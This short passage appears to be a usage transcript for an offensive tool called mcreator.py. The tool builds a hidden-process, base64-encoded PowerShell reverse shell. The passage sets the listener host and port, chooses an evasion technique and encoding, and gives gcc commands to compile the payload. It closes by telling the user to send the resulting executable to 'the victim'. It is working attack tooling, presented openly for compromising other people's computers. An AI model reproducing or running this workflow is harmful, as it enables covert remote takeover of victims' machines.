```
python mcreator.py -rsg console

```

```
creator > set LHOST 192.168.0.101

LHOST = 192.168.0.101

creator > set LPORT 4444

LPORT = 4444

creator > set reverse_shell powershell

Technique (show techniques) : 1

Technique = strstr

creator > set encode_type base64

show encode_types

creator > run

[+] Hidden Process Base64 Encoded Powershell Reverse Shell generated                [+]

[+] How to compile : gcc lib/decode.c lib/pwshell.c -o pwshell                      [+]

[+]                     Technique = strstr                                          [+]

[+] After compiling you can send the reverse shell(pwshell.exe) to the victim       [+]

```